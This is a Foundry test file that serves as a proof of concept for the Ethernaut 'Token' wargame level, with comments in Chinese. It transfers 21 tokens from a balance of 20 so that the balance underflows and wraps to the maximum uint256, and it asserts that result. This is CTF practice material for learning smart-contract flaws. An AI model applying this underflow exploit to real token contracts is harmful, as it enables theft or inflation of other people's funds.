// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {Token} from "../src/Token.sol";

// Ethernaut 第 5 关 Token 的 Foundry PoC：
// 部署者开局只有 20 枚，转 21 枚给别人——减法下溢回绕，
// 自己的余额变成 2^256 - 1。本地复现用户已在 Sepolia 上通关的打法（无帮手合约）。
contract TokenPoC is Test {
    Token token;
    address other = address(0x1111111111111111111111111111111111111111);

    function setUp() public {
        token = new Token(20);
    }

    function testUnderflowWrapsBalance() public {
        assertEq(token.balanceOf(address(this)), 20);
        token.transfer(other, 21);
        assertEq(token.balanceOf(address(this)), type(uint256).max);
        assertEq(token.balanceOf(other), 21);
    }
}
